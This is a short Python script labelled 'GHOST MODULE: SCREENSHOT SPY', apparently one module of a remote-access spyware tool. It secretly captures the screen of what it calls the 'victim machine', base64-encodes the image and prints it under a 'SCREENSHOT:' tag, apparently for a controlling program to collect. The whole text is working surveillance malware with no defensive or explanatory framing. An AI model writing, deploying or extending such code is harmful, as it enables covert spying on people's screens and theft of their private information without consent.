# GHOST MODULE: SCREENSHOT SPY
import pyautogui
import io
import base64

try:
    # Capturing screen
    screenshot = pyautogui.screenshot()
    
    # Save to memory buffer
    buffer = io.BytesIO()
    screenshot.save(buffer, format="PNG")
    
    # Encode to base64
    img_str = base64.b64encode(buffer.getvalue()).decode()
    
    # Send using special protocol tag
    print(f"SCREENSHOT:{img_str}")
    
except ImportError:
    print("[!] Error: 'pyautogui' module not found on victim machine.")
except Exception as e:
    print(f"[!] Screenshot Error: {e}")
